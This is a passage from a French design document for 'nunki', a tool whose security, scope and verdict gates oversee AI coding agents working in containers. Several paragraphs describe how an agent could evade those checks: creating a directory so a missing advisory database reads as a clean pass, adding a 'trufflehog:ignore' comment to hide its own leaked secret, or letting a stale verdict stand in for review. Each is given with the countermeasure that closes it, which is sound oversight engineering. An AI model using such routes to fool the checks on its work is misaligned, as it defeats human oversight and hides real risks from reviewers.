   **sur l'hôte** et montée en lecture seule. Ce qui juge l'agent reste hors
   de sa portée par construction, comme les scripts de stack — et une porte
   dont la réponse dépend d'une base doit **dire la date de cette base**,
   sans quoi elle rend un verdict sans dire de quand il date.

   **Où elle vit, et qui la remplit**, en trois points.

   Elle est **partagée** entre les projets et montée en lecture seule à un
   chemin fixe du conteneur. Partagée parce que c'est la même donnée pour toute
   stack donnée : un volume par slot dupliquerait un dépôt de plusieurs
   centaines de méga-octets autant de fois qu'il y a de slots.

   Un emplacement `~/.nunki/advisories/<stack>/`, aux côtés de ce que
   `~/.nunki/` tient déjà de commun — les comptes, la consommation, le
   registre des sessions — **ne tient pas**, et le
   paragraphe « `nunki` ne la rafraîchit pas » deux points plus bas dit
   pourquoi : l'outil possède la disposition de sa base et refuse un chemin
   d'une autre forme. L'emplacement est donc celui de l'outil, sur l'hôte, et
   la stack le déclare dans un fichier plat de son fragment — côté Rust,
   `~/.cargo/advisory-db`.

   Un **bind en lecture seule et non un volume nommé**, pour une raison
   mécanique : un volume nommé ne s'écrit que depuis un conteneur, et
   celui-ci est rempli par l'hôte. Le remplir en volume demanderait de lever
   un conteneur auxiliaire pour rien. C'est la forme que les fichiers
   d'identifiants de test utilisent déjà.

   **`nunki` ne la rafraîchit pas.** L'outil possède la disposition de sa
   base : mesuré, cargo-deny crée un `advisory-db-<empreinte>`
   dérivé de l'URL, et **refuse** un chemin qui n'a pas cette forme. Un
   `git clone` générique ne le satisferait donc pas, et chaque écosystème aura
   la sienne. Le rafraîchissement est une commande de l'outil, sur l'hôte,
   lancée par l'humain ou par sa CI ; `nunki` monte et rapporte. Aucune URL
   déclarée par un projet n'est clonée par `nunki`, et l'agent reste sans
   forge.

   **Mais `nunki` en dit l'âge, et il le lit sans rien savoir de l'écosystème.**
   Mesuré : `git -C <dir> log -1 --format=%cI` rend la date de la dernière
   publication, les bases d'avis étant de simples dépôts git. La stack déclare le chemin de sa base dans un fichier
   plat de son fragment — même famille qu'`allow.txt` et `caches.txt` — et le
   script y pointe son outil. **Deux lignes** : le chemin, puis la commande de
   l'outil qui la remplit. `nunki` répète cette commande mot pour mot à qui
   doit remplir la base, et n'en nomme aucune lui-même : une phrase écrite
   dans le cœur pour une stack est fausse pour les autres — mesuré (#165), une
   mission Python s'est vu dire de lancer `cargo deny`. Un fragment d'avant la
   seconde ligne n'en nomme pas : la phrase renvoie alors à son fichier.

   **Absente ou illisible, la porte est `Unplayed` et non rouge.** C'est un
   verdict sur la machine et non sur l'agent, la distinction que la batterie
   fait déjà entre « il n'y a rien à jouer » et « c'est rouge ». Le flux
   s'arrête, ce qui est honnête : une porte de sécurité qui n'a pas pu
   consulter sa base ne doit pas rendre vert, et le remède tient en une
   commande sur l'hôte.

   **Et ce remède suffit, parce que `nunki verify` monte ce que l'hôte a
   rempli depuis.** Le profil est écrit au lancement, et la base n'y est
   montée que si elle existe alors — absente, le moteur créerait un répertoire
   vide à sa place, lu comme « rien à signaler ». Remplie après, elle
   n'atteint donc jamais le conteneur levé, et la porte restait injouable quoi
   que fasse l'humain. `nunki verify` ajoute au profil levé les montages de
   base qui lui manquent, **et eux seuls**, puis le relève comme tout relevage
   (4.2) : le moteur recrée l'agent avec la base. Pas une régénération : elle
   relirait le compte, le périmètre et les services, et changerait en pleine
   mission ce que personne n'a demandé. Le fichier reste à l'humain seul :
   il est au HQ, et celui qu'un `nunki` plus ancien a écrit porte encore le
   jeton (4.3). Rien n'est recréé tant qu'une campagne de
   mutation ou l'application lancée pour un rôle vit dans ce conteneur. La
   porte dit lequel des deux remèdes vaut : la commande de la stack quand
   l'hôte n'a pas la base, `nunki verify` quand il l'a.

   **Et `nunki check` le dit avant.** Une base qu'une stack déclare et que la
   machine n'a pas est rouge, avec la commande de la stack : trouvée à la
   porte 8, elle coûte le premier run entier du codeur, au bout duquel le
   moniteur s'arrête. Le contrôle ne crée jamais le répertoire, pour la même
   raison que le montage.

   Écarté pour l'instant, et nommé pour qu'on sache qu'il l'a été : un verbe
   qui lancerait la commande de rafraîchissement de la stack **sur l'hôte**.
   Ce serait le seul endroit où un script de fragment tournerait hors d'un
   conteneur — une frontière de confiance nouvelle, pour une commodité.

   **Et « une base par son nom » et « une révision » ne sont pas la même
   chose, le compilateur le dit.** Deux fonctions de même signature,
   `(&Path, &str)`, qui ne se distinguent que par un commentaire disant à
   l'appelant laquelle prendre, sont une garde qui échoue. Une révision est
   donc un type à part, et seul le résolveur en fabrique une à partir d'un
   nom.

   **Et « ce que la branche a apporté » n'a qu'une lecture.** La porte 4, la
   porte 7 et le lanceur de campagne parlent tous du même ensemble ; la
   porte 7 juge une campagne sur l'empreinte de ce sur quoi elle a tourné,
   donc une divergence entre le lanceur et elle est une porte que rien ne peut
   satisfaire : la porte réclame sans fin une campagne qui vient de tourner.
   Le calcul vit donc **dans le
   lanceur lui-même**, qui reçoit le nom de la base et non une liste : ce n'est
   pas une règle que le prochain appelant doit connaître, c'est un appel qu'il
   ne peut pas contourner.

   **Et « la base » est celle dont la branche est partie.** Dans un slot —
   un clone dont l'`origin` est le projet sur cette machine — `run::branch`
   part de `origin/<base>` après l'avoir rafraîchie, tandis que la branche
   locale du même nom est écrite une fois, à la création du slot, et ne bouge
   plus jamais. Dès la deuxième mission les deux divergent : pour une branche
   n'ayant **rien** touché, `dev...HEAD` nomme tous les fichiers de la mission
   précédente, et `origin/dev...HEAD` n'en nomme aucun. Les portes 4, 7 et 8
   lisent toutes cet ensemble : la campagne de mutation tournerait sur des
   fichiers que la mission n'a jamais ouverts, le point de fourche de la
   porte 8 serait en retard d'une fusion, et la porte 4 rougirait dès que la
   base a gagné entre-temps un chemin protégé. La référence distante passe donc
   d'abord, la locale restant le recours d'un clone dont l'origine ne porte
   pas la base.

   **Ce qui bloque est ce qui est nouveau depuis la base.** Un avis paru cette nuit dans une dépendance que la
   branche n'a jamais touchée est déjà sur `dev` : arrêter la mission punit
   le mauvais changement, pour une cause hors de portée de l'agent — la
   réparer le ferait sortir de son périmètre, donc échouer la porte 4. Même
   grammaire que la porte 4 (les chemins touchés) et la porte 7 (l'empreinte
   des fichiers touchés) : **ce qui est nouveau depuis la base appartient à
   la mission, ce qui préexiste appartient au projet.**

   **Mais le préexistant est rendu, jamais tu.** C'est la condition de la
   règle ci-dessus et non un ornement : une porte qui ne peut pas dire « je
   sais, et ce n'est pas de cette mission » ment par omission. Chaque constat
   préexistant paraît dans la sortie de la porte et dans `PR.md`, sans la
   rougir. Le risque est assumé et nommé ici : **la dette d'un dépôt ne se
   résorbe pas toute seule**, et aucune mission de fonctionnalité ne la
   forcera. Son foyer est un audit — la sécurité mécanique jouée hors
   mission, sur un dépôt entier.

   Le contrat porte donc un champ de plus, `was_at_base`, et `nunki` décide
   dessus sans savoir ce qu'est un lockfile : `was_at_base` faux et pas
   `accepted` → rouge ; `was_at_base` vrai et pas `accepted` → constat. La
   comparaison est **au script**, comme le reste de l'écosystème : `nunki`
   lui passe la base, comme il passe les chemins touchés à `mutation.sh`.

   **La base passée est un commit, jamais un nom de branche**, et c'est le
   point de fourche — `git merge-base HEAD <base>`, résolu par `nunki` sur
   l'hôte dans le slot. La raison est la forme de la copie propre de `HEAD` :
   un clone détaché de l'arbre du slot, qui ne porte aucune branche locale, et
   que le rafraîchissement ne nourrit que par `git fetch <arbre> HEAD` — donc
   aucune référence de suivi ne bouge non plus. Un nom n'y résout rien :
   `git rev-parse --verify dev` dans la copie répond « Needed a single
   revision », et un constat que la base portait déjà revient
   `was_at_base: false`, donc rouge. Le même script, dans le même conteneur,
   avec le commit : `was_at_base: true`. Le point de fourche et non la tête de la base, parce que la porte 2
   a déjà dit que la branche est en avance sur sa base : la fourche est un
   ancêtre de `HEAD`, donc dans la copie par construction, tandis que la tête
   peut avoir avancé depuis le clone et n'y être pas.

   **Et une base illisible arrête le script au lieu de comparer à rien.** Un
   code de sortie à lui — 70, à côté du 69 de la base d'avis — et `nunki` le
   lit comme *non jouée* : un verdict sur la machine et non sur l'agent. Un
   script qui avertirait sur stderr et poursuivrait rendrait tout nouveau, et
   la porte rougirait sur ce que la branche n'a pas apporté, ce que cette
   section demande précisément de ne pas faire.
   Côté Rust, `git worktree add` sur la base puis la même commande dans cet
   arbre. Il n'y a pas de voie « sans second checkout » : le `-f <lockfile>`
   est propre à `cargo-audit`, et `cargo-deny` — mesuré — passe par les
   métadonnées de cargo et refuse un dossier qui n'a qu'un manifeste et un
   lockfile (« no targets specified in the manifest »). Le worktree est une
   opération git locale et rien n'y est compilé : le coût réel est un
   checkout, pas une construction.

   Deux fuites cherchées et absentes, mesurées sur le raisonnement plutôt que
   supposées : un codeur **ne peut pas déguiser** une vulnérabilité en
   préexistante, parce que la comparaison porte sur les avis *rapportés* et
   non sur la base de données — monter une lib vers une version vulnérable
   fait paraître l'avis à `HEAD` et pas à la base. Et il ne peut pas
   s'auto-délivrer une exception, `deny.toml` étant dans
   `protected_paths.refuse`.

   **Une troisième voie écartée : le seuil de sévérité.** Faire bloquer une
   critique préexistante et pas une basse est la pratique courante ailleurs,
   et c'est un seuil — que la porte 7 refuse explicitement deux points plus
   haut (« Pas de seuil »). Un seuil ici casserait la cohérence de la
   doctrine, et tous les avis ne portent pas de score. Écartée avec la voie
   du délai de grâce, qui est le même seuil habillé en date.

   **Un secret est toujours l'affaire d'un humain.** Tout ce qui suit sur les avis — le correctif, le remplacement,
   l'exception qui se périme — ne veut rien dire pour un secret commité, et la
   raison n'est pas sa gravité : **aucune action d'agent ne le ferme.** Le
   retirer dans un commit suivant le laisse dans l'histoire de la branche, et
   `nunki` n'en réécrit aucune. La porte 4 tient déjà exactement ce
   raisonnement — « un commit interdit puis reverté laisse un arbre propre et
   une histoire sale ». S'arrêter n'est donc pas une politique, c'est le seul
   résultat honnête.

   Des deux côtés de la base, et la différence n'est pas la gravité mais ce
   que pousser cette branche ajoute : **nouveau dans la branche, cela rouge**
   — la branche ne doit pas partir ; **déjà là avant elle, c'est rendu sans
   rouge** — c'est déjà sur la base, et arrêter la mission ne le dé-fuite
   pas. Dans les deux cas cela remonte à l'humain, et la révocation du secret
   se fait hors de `nunki`.

   **Et un faux positif doit pouvoir être dit une fois.** Les scanners de
   secrets sont bruyants : fixtures de test, clés d'exemple, blobs qui
   ressemblent à des clés. Sans un moyen de marquer « ce n'en est pas un »,
   la mission se rearrête sur le même constat à chaque reprise. `accepted`
   vaut donc pour un secret comme pour un avis — et comme un secret n'a pas de
   `fix`, cette exception-là ne se retire jamais toute seule.

   **Où elle vit : dans le HQ du projet**, à `hq/SECRETS.txt`, et pas dans le
   mécanisme propre à l'outil, ni ailleurs :

   - *Pas dans l'outil.* `trufflehog` n'a d'exception qu'un commentaire
     `trufflehog:ignore` **dans la ligne de code** — une ligne que l'agent
     édite légitimement, donc six caractères lui suffiraient à faire taire
     son propre constat. C'est pourquoi le fragment passe `--no-ignore-tag` :
     tout est rapporté, et ce qui est accepté se décide hors du conteneur.
   - *Pas dans le dossier de mission.* L'exception partirait sous `archive/`
     avec la mission, et le même secret arrêterait la suivante sur la même
     ligne. C'est le problème « jour 1 / jour 25 » posé pour les avis, et il
     se pose identique ici.
   - *Pas dans le dépôt.* Un fichier d'exceptions de secrets est la liste des
     endroits où il y a eu un secret, donc une carte ; et un dépôt se publie.
     `deny.toml` y vit parce que la CI le lit et qu'un avis est public ;
     aucune des deux raisons ne vaut ici.

   Le HQ est à l'humain, il n'est jamais monté en entier, et il survit à
   toutes les missions. Le fichier est monté **en lecture seule** dans le
   conteneur et passé au script en argument, comme la base d'avis : la pile
   dit ce dont elle a besoin, `nunki` dit où cela atterrit.

   **Le point de montage n'est pas sous `/work`, et la règle vaut pour tout
   ce qui juge l'agent.** Dans le conteneur, l'agent est
   propriétaire de `/work` (le Dockerfile le lui donne), donc `mkdir -p
   /work/advisories` réussit, tandis que `mkdir /nunki` est refusé — `/` est à
   root. Un chemin monté *conditionnellement* sous `/work` est donc, le jour
   où il n'est pas monté, un chemin que l'agent fabrique. Monté sous une
   racine que l'image ne crée pas, Docker crée le parent au nom de root, et
   l'absence de montage reste une absence.

   Ce n'est pas une précaution théorique : **une base d'avis montée sous
   `/work` ouvre une faille réelle.** Sans montage et avec le dossier de
   l'agent à sa place, `security.sh` répond `exit=0` sans constat là où il
   doit 69 — l'agent blanchit « je n'ai pas pu regarder » en porte verte, et
   il suffit d'un `mkdir`. Les deux montages conditionnels de la
   porte 8, la base d'avis et les décisions humaines, vivent donc sous cette
   racine.

   **Et c'est `nunki` qui l'écrit, jamais une main.** `nunki secret accept
   <id> --because <raison>`, avec `secret list` et `secret forget` ; `--because`
   obligatoire, pour la raison qui le rend obligatoire ailleurs — un risque
   accepté sans raison n'est pas accepté, il est oublié. Le verbe est au
   projet et non à une mission, ce qui est aussi la condition de l'agent de
   sécurité lancé hors mission. L'identifiant refuse l'espace : une ligne est
   `<id> <raison>`, et le script les sépare dessus.

   **L'outil, côté Rust et côté tout le monde : `trufflehog`**, et non
   `gitleaks`, malgré son fichier d'exceptions : **la porte d'image le
   refuse, et elle a raison**.
   Mesuré : son binaire 8.30.1, publié en mars 2026, embarque
   `golang.org/x/crypto v0.35.0` de février 2025 — treize mois de retard à sa
   propre sortie — et porte 33 avis critiques ou élevés **dont le correctif
   existe**, sur `x/crypto`, `x/net` et `x/text`. Ajouter à une porte de
   sécurité l'outil le moins entretenu de l'image n'est pas défendable, et
   33 exceptions sous une raison unique ne sont pas une acceptation écrite.

   `trufflehog` v3.97.5 porte `x/crypto v0.53.0`, plus récent que la version
   qui corrige ces avis. `noseyparker` est **archivé**. `detect-secrets`
   demanderait Python dans l'image. `kingfisher` est sérieux — MongoDB — mais
   il est écrit en Rust, et
   c'est ce qui l'écarte : mesuré, la porte d'image ne lit que les binaires
   Go. Le choisir ne rendrait pas l'outil plus sûr, cela **cesserait de poser
   la question** — et le prochain problème de cette forme arriverait sans
   prévenir. Un binaire que la porte inspecte à chaque build vaut mieux qu'un
   binaire qu'elle ne voit pas. Au passage : le crate `kingfisher` de
   crates.io est un homonyme de 2023, sans rapport.

   Ce n'est pas un fragment de stack mais un outil du **scan lui-même** : le
   même pour Rust, Python ou Next.js, puisqu'un secret n'a pas d'écosystème.
   Il entre dans l'image comme le reste, au build, sur l'hôte — jamais
   téléchargé depuis un conteneur d'agent.

   **Et son binaire Linux est dépouillé, donc la porte d'image ne l'inspecte
   pas.** Mesuré : 36 Mo sans en-têtes de section contre 170 Mo pour la
   version macOS, et aucun module lisible — là où celui de gitleaks expose les
   siens, ce qui lui vaut son refus. Dit ici pour qu'on ne
   prenne pas ce vert-là pour un verdict : sur ce binaire, la porte ne dit
   pas « propre », elle ne dit rien. C'est une lacune de la porte, pas un
   risque d'exécution — ce scanner lit des fichiers locaux dans un conteneur
   sans réseau — et elle est notée plutôt que comblée.

   Mesuré sur trufflehog 3.97.5, chaque champ du contrat y
   trouve sa source :

   - `SourceMetadata.Data.Git` donne `file`, `line` et `commit` ; les deux
     premiers font le `where`, et le troisième donne `was_at_base`
     **exactement**, par `git merge-base --is-ancestor <commit> <base>` : on
     sait quel commit a introduit le secret, pas seulement qu'il est là ;
   - `DetectorName` nomme la règle. L'`id` est composé —
     `<commit>:<fichier>:<détecteur>:<ligne>` — parce que l'outil n'en publie
     pas un, et qu'un constat doit pouvoir être nommé pour être accepté ;
   - `fix` reste vide, parce qu'un secret n'en a pas. Il se révoque ;
   - `Verified` dit si le secret a été essayé contre son service. Dans un
     conteneur sans forge il vaut toujours `false`, et `nunki` ne s'en sert
     pas : ce serait une sonde qui ne peut pas réussir.

   **La vue non filtrée s'obtient, et elle est obligatoire.**
   `--no-ignore-tag` rend aussi les constats qu'un commentaire
   `trufflehog:ignore` fait taire — mesuré : deux jetons, un seul rendu par
   défaut, les deux avec le drapeau. `nunki` le passe **toujours**, et la
   raison est une règle et non un réglage : ce commentaire vit **dans la
   ligne de code**, que l'agent édite légitimement. Sans ce drapeau, un agent
   pourrait faire taire son propre secret en ajoutant six caractères.

   **Donc une exception de secret ne vit pas dans le dépôt.** C'est l'inverse
   de la règle des avis, et pour une raison qui prime ici :
   là-bas `deny.toml` est protégé par les chemins refusés de la porte 4, et
   une ligne de code ne peut pas l'être. La liste des constats acceptés vit
   donc dans le home du projet, hors de portée, et `nunki` la rend en lecture
   seule dans le dossier de mission — le chemin qu'`ALLOWLIST.txt` a déjà
   ouvert : le propriétaire déclare hors d'atteinte, l'agent lit quand même.

   Que les deux familles s'y prennent différemment n'est pas une faiblesse :
   le contrat est le même, et comment chaque script l'honore est l'affaire de
   ses outils. C'est précisément ce que l'agnosticisme achète.

   **L'analyse statique**, la troisième famille que la porte porte, passe par
   le même contrat : `kind: "lint"`, un `where` qui est un `fichier:ligne`,
   pas de `fix`, pas de `via`. Ce que l'agent en fait est le cas ordinaire —
   il le corrige, puisque c'est son propre code.

   **Ce que l'agent fait d'un avis**, en trois cas :

   1. **aucun avis** — on continue ;
   2. **avis avec correctif** (`patched` non vide) — l'agent l'applique :
      montée de version, batterie rejouée, commit. Aucun humain. C'est le cas
      courant, y compris pour une dépendance **transitive**, qu'un
      `cargo update -p` corrige sans toucher au parent dès que sa contrainte
      autorise la version corrigée ;
   3. **avis sans correctif** (`patched` vide) — et là seulement, deux voies.

   **La voie a : changer de librairie**, et elle a elle-même trois cas :

   - la librairie est **explicitement voulue** par le propriétaire : interdit
     de la remplacer, on va en b ;
   - rien n'a été dit sur elle : elle peut être remplacée. L'agent le tente,
     la vérification est automatique — il rejoue `security.sh`, qui lui dit
     s'il a échangé un avis contre un autre — et il **le dit dans `PR.md`**,
     parce qu'un changement de dépendance se relit ;
   - c'est une dépendance **d'une librairie explicitement voulue** : le
     parent ne peut pas être remplacé, on va en b.

   « Explicitement voulue » doit être **lisible par une machine**, sans quoi
   les deux premiers cas ne se distinguent pas. C'est une section de
   `nunki.yaml`, qui vit hors du dépôt et n'est
   **jamais montée**, donc que l'agent ne peut pas réécrire :

   ```yaml
   dependencies:
     keep:
       - name: tokio
         because: the runtime the whole service is built on
   ```

   Mais l'agent doit quand même la **lire**, sinon il tenterait le
   remplacement et dépenserait la tentative que `keep` existe pour épargner.
   Le dépôt a déjà cette forme pour le périmètre : le propriétaire déclare
   hors de portée, `nunki` rend la liste effective en lecture seule dans le
   dossier de mission, l'agent la lit — c'est `ALLOWLIST.txt`. `keep` suit le
   même chemin, et l'agent n'a rien à analyser puisqu'il lit de la prose.

   **Ce qui la fait respecter est la revue humaine, et c'est dit comme tel.**
   Un changement de dépendance est visible dans le diff d'une pull request
   que personne ne fusionne sans la lire. C'est un confort au sens de 3.2, pas
   une enforcement : rien dans le conteneur n'empêche l'agent de passer
   outre. Le rendre mécanique demanderait à chaque stack de détecter qu'une
   librairie `keep` a disparu de son manifeste — beaucoup de travail par
   écosystème pour un cas rare, et c'est pourquoi ce n'est pas fait.

   **La liste part vide et se remplit une entrée à la fois**, plutôt que
   pré-remplie à `nunki init` avec les librairies déclarées. Deux raisons : lister les dépendances d'un projet,
   c'est analyser `Cargo.toml`, `pyproject.toml` ou `package.json` — la
   stack de retour dans le cœur, ou un script de fragment de plus dans chaque
   écosystème ; et `init` ne tourne qu'une fois, donc une librairie ajoutée
   au deuxième mois ne serait jamais proposée, alors que c'est justement
   celle à laquelle personne n'a pensé. Le seul moment où `keep` compte est
   celui où un remplacement est envisagé — rare — et la question se pose alors
   sur **une** librairie, à laquelle le propriétaire répond une fois. Chaque
   entrée porte ainsi une raison, parce qu'elle a été écrite en réponse à une
   vraie question.

   **La voie b : accepter le risque, et c'est l'humain.** C'est un jugement
   que rien ne peut vérifier, donc la même règle que pour un survivant
   « équivalent » de la porte 7 : *cet avis n'est pas à l'agent de le
   donner*. L'exception s'écrit dans la liste `ignore` de `deny.toml`, avec
   sa `reason`, et **non** au HQ : c'est la convention de Rust, `deny.toml` doit vivre
   dans le dépôt puisque la CI s'en sert, et une exception de sécurité y est
   **relue en pull request** au lieu d'être enfouie là où personne ne la
   voit. L'agent ne peut pas l'écrire lui-même : `nunki init` met déjà
   `deny.toml` dans `protected_paths.refuse`, et la porte 4 refuse tout
   commit qui y touche.

   Une raison qui **nomme** vaut mieux qu'une qui dit « risque accepté ». Le
   cas le plus fréquent d'acceptation n'est pas « pas de correctif » mais
   « le code vulnérable n'est pas atteignable » — que `cargo-deny` ne sait
   pas voir, et dont la raison peut au moins nommer la
   fonction.

   **Une exception se revérifie à chaque mission, et se retire toute seule.**
   Une exception posée au jour 1 faute de correctif n'a plus lieu d'être le
   jour où le correctif sort, et personne n'y repensera. Une date
   d'expiration est **écartée** :
   cargo-deny 0.20.2 n'en accepte pas (mesuré : la liste `ignore` ne connaît
   que `id` et `reason`), et surtout une date est une devinette là où la
   vraie condition est mécanique. À chaque passage de la porte, pour chaque
   id de `ignore` :

   - `patched` vide → l'exception vaut encore, on continue ;
   - `patched` non vide → **l'exception est périmée, un correctif existe :
     applique-le**, et retire l'exception.

   **Une exception qu'aucun correctif ne peut périmer.** Deux cas, et une
   seule règle.

   Le premier : les avis qui **ne sont pas des vulnérabilités** —
   `unmaintained`, `unsound`, `notice`, `yanked`. Leur `fix` est vide *par
   nature* et le restera, donc la revérification ci-dessus ne les touchera
   jamais. Le second : un **faux positif de secret**, qui n'a pas de `fix`
   non plus et n'en aura jamais.

   Dans les deux cas l'exception est **permanente**, et il vaut mieux le dire
   que de faire semblant qu'elle expirera. Ce ne sont pas deux mécanismes :
   c'est le même, et la règle est que `nunki` distingue, dans ce qu'il rend,
   une exception qu'un correctif peut lever d'une exception que rien ne
   lèvera. Les premières sont une dette qui se résorbe ; les secondes sont
   une décision qui se relit, et leur seule sortie est la voie a — changer de
   librairie, ou l'outil qui crie à tort.

   `kind` est dans le contrat pour que cette règle se dise sans nommer un
   outil : Python et Next.js porteront la même distinction sous d'autres noms.

   **Exemple réel.** Un projet dont `alloy` dépend de `paste`, que RUSTSEC-2024-0436 signale
   `informational = "unmaintained"` avec `patched = []`. Impossible à monter.
   L'avis nomme pourtant une issue — `pastey`, « a drop-in replacement » —
   mais elle est **hors d'atteinte** : il faudrait un `[patch]` vers un fork,
   et la section 7 interdit les dépendances git, ce que `deny.toml` applique.
   La voie a n'existe donc pas ici, et le cas tombe en b sans l'avoir choisi.
   C'est le contrat en entier sur une seule ligne : `kind: "unmaintained"`,
   `where: "paste 1.0.15"`, `via: "alloy"`, `fix: ""`, `accepted` renseigné,
   `was_at_base: true`.

Ces huit portes sont celles du **codeur**. Appliquées telles quelles aux deux
autres rôles elles seraient indéfinies ou absurdes — une batterie sans
services pour l'intégrateur, une mutation de tests système, un `PR.md` pour
une sécurité qui ne commite pas. Donc : **chaque rôle a les portes qui correspondent à ce
qu'il produit.**

| porte | codeur | intégrateur | sécurité |
|---|---|---|---|
| 1 arbre propre | oui | oui | sans objet (arbre en lecture seule) |
| 2 branche non protégée, en avance | oui | oui | sans objet |
| 3 bloc de reprise nomme `HEAD` | oui | oui | oui (son journal) |
| 4 périmètre | chemins protégés, zone de tests si mission de tests, jamais le fichier de services | **le câblage seulement** : la liste de chemins de son `MISSION.md` (tests système, configuration de test, fixtures, ordre des migrations) ; tout commit hors liste est hors périmètre, et le fichier de services l'est même si la liste le nomme | sans objet |
| 5 livrable | `PR.md` | `PR.md` complété de la section intégration | le rapport, dans `VERDICT.json` |
| 6 batterie | oui | **ses tests système verts**, dans le profil système | sans objet |
| 7 mutation | oui | non (des tests système et de la configuration ne se mutent pas) | non |
| 8 sécurité mécanique | audit des dépendances, scan de secrets, analyse statique par stack (`security.sh`) | idem sur ses commits | sans objet (il attaque ce qui tourne) |
| verdict | implicite : portes vertes | `INTEGRATED` / `BROKEN` | `CLEAR` / `FINDINGS` |

**Les lignes 4 et 7 tiennent ensemble, et la porte 4 le vérifie.** La ligne 7
dispense l'intégrateur de la campagne **parce que** la ligne 4 borne son
périmètre au câblage : tests système, configuration de test, fixtures, ordre
des migrations. Rien là-dedans ne se mute, donc il n'y a rien à mesurer.

L'accord ne tient que tant que la liste de câblage s'en tient à la ligne 4.
Une mission qui déclare `src/**` en câblage le rompt en silence : l'intégrateur
écrit du code de production, la porte 4 le laisse passer puisque la mission l'a
listé, et la porte 7 ne le regarde jamais. Un câblage qui nomme
`src/infrastructure/postgres/**` laisse l'intégrateur y écrire tout un
adaptateur que rien ne mute, jusqu'à ce qu'un **codeur** touche le fichier
plus tard et que la campagne rende d'un coup des centaines de survivants.

La porte 4 de l'intégrateur refuse donc un chemin de **source de production**
même déclaré en câblage, et le dit avec sa conséquence — « la porte 7 ne tourne
pas pour l'intégrateur, donc rien ne le mutera jamais ». Un fichier de
migration sous `src/` reste du câblage : c'est l'extension qui tranche, pas le
préfixe, et un chemin de test n'est jamais de la source de production quelle
que soit la sienne.

**Le verdict et le `HEAD`, quand l'intégrateur commite.** « On ne pousse que
si les trois verdicts portent le `HEAD` courant » serait impossible dès que l'intégrateur ajoute un
commit derrière celui du codeur. La règle juste : chaque verdict porte le
commit de **son** rôle, et le verdict du codeur **reste valable tant que tout
ce qui a été ajouté après lui n'est que du câblage de l'intégrateur** passé
par sa porte 4. `nunki push` exige donc `INTEGRATED` et `CLEAR` sur le dernier
commit, et le verdict du codeur sur un ancêtre dont la différence ne contient
que des commits de câblage. Un commit après le sien qui touche au code métier
invalide son verdict, et le codeur repart en volet. Sans intégrateur
(`integration: none`), le verdict du codeur est sur le dernier commit et la
règle de l'ancêtre ne sert pas : la liste de câblage est alors **vide, pas absente**, donc n'importe quel
commit après celui du codeur invalide son verdict, ce qui est exactement ce
que « personne n'avait le droit de commiter après lui » veut dire.

**Où vivent les verdicts.** `VERDICT.json` n'en porte
qu'un à la fois et chaque rôle l'écrase : le fichier ne peut donc plus
répondre « l'intégrateur est-il passé, et sur quoi ? » une fois que la
sécurité a écrit. C'est **l'état de `nunki`** qui porte les verdicts et leurs
`HEAD` (4.2 le disait déjà), et c'est là que `nunki push` les lit. Un rôle qui
conclut à nouveau **remplace** sa réponse précédente : un `INTEGRATED`
d'avant une correction n'est pas un second avis, c'en est un périmé, et
garder les deux laisserait `nunki push` trouver le vert qu'il cherche parmi des
réponses portant sur d'autres commits. Le verdict du codeur, lui, est
implicite — ses portes étaient vertes — et ce qui est enregistré est le
commit sur lequel elles l'étaient.

Puis, dans l'ordre et selon la forme déclarée : la mission d'**intégration**
(le livrable est connecté à ses infrastructures et les tests système passent,
dans le profil système), puis la mission de **sécurité** (le livrable, intégré
s'il y a des services, est attaqué et le rapport est `CLEAR`). L'ordre n'est
pas arbitraire : on ne pentest pas un système qui n'est pas encore branché.

### 4.5 Le flux d'une mission, et les règles d'itération

Le flux tient en une boucle par étape,
et le HQ est le seul à tenir le volant.

```text
HQ lance le CODEUR (profil mission)
   le codeur travaille par lots, run après run, commite lot après lot,
   jusqu'à la fin de sa mission (portes 1-4 à chaque run, 5-7 et la
   sécurité mécanique à la fin)
[si integration: services]
HQ lève le profil système sur le même slot, lance l'INTÉGRATEUR sur ce HEAD
   ├─ BROKEN  : l'intégrateur écrit son constat dans son journal et son
   │            VERDICT.json ; le HQ reprend la main, le transcrit dans le
   │            FOLLOWUP_HQ.md du codeur, et relance le codeur en volet —
   │            tant que l'intégrateur échoue
   └─ INTEGRATED
[si security: agent]
HQ lance la SÉCURITÉ sur ce HEAD (profil système s'il y a des services, sinon
   profil mission ; arbre en lecture seule)
   ├─ FINDINGS : même principe — journal de la sécurité, le HQ reprend, renvoie
   │             au codeur, et l'intégrateur REJOUE avant la sécurité, puisque
   │             le code a changé
   └─ CLEAR
la CONTRE-ÉPREUVE de la porte 7, au HEAD final (4.4)
l'HUMAIN valide ──► nunki push : la branche est poussée, la pull request ouverte
```

Une étape absente parce que la forme de la mission ne la déclare pas n'est
pas une étape sautée : elle est **absente par déclaration validée**, et le
résumé de `nunki verify` le dit en ces mots. Une porte qui ne peut pas s'exécuter,
elle, échoue toujours.

Ce que la boucle veut dire, et ce qu'elle ne veut pas dire.

- **L'échec revient toujours au codeur.** L'intégrateur et la sécurité ne
  touchent pas au code métier ; ce qu'ils constatent, c'est que le code ne
  tient pas face au réel. Le câblage et l'environnement, l'intégrateur les
  corrige lui-même dans sa mission, run après run, avant de conclure : un
  `BROKEN` dit « le code doit changer », pas « je n'ai pas réussi à brancher ».
- **Le constat vit dans le journal du rôle qui l'a fait**, et c'est le HQ qui
  le porte au codeur, dans son `FOLLOWUP_HQ.md`, daté. L'agent ne parle
  jamais directement à un autre agent : tout passe par le HQ et par des
  fichiers, pour que la perte d'une session ne perde rien.
- **Un verdict vaut pour un `HEAD`.** `VERDICT.json` porte le commit sur
  lequel le rôle a conclu, et `nunki` le refuse s'il ne correspond pas au `HEAD`
  réel. Et un verdict vaut pour le run qui l'a écrit : `VERDICT.json` est un
  seul fichier pour toute la mission, que chaque rôle peut écrire. Un verdict
  laissé par un run antérieur, dont quelque chose aurait déplacé le `head`,
  serait sinon lu comme celui du run suivant du même rôle, qui n'en a écrit
  aucun : une revue que personne n'a faite, et que `nunki` lèverait lui-même si
  tous ses constats étaient `LOW` ou `INFO`. C'est pourquoi le fichier est vidé
  avant chaque nouveau run (4.1), et qu'un run qui finit sans verdict est un
  échec de mission. Un nouveau commit du codeur rend caducs l'`INTEGRATED` et le `CLEAR`
  précédents : après une correction, l'intégrateur rejoue, puis la sécurité.
  `nunki push` refuse sans les deux verdicts sur le `HEAD` courant — tant
  qu'il reste un tour de sécurité (voir plus bas, tours épuisés).
- **`nunki push` rejoue la porte 7 sur ce qu'il pousse.** Il refuse sans
  mesure sur le `HEAD` — la contre-épreuve, ou la campagne quand rien n'a
  bougé depuis (4.4) — (et nomme `nunki mission mutants <id>`, qui en lance
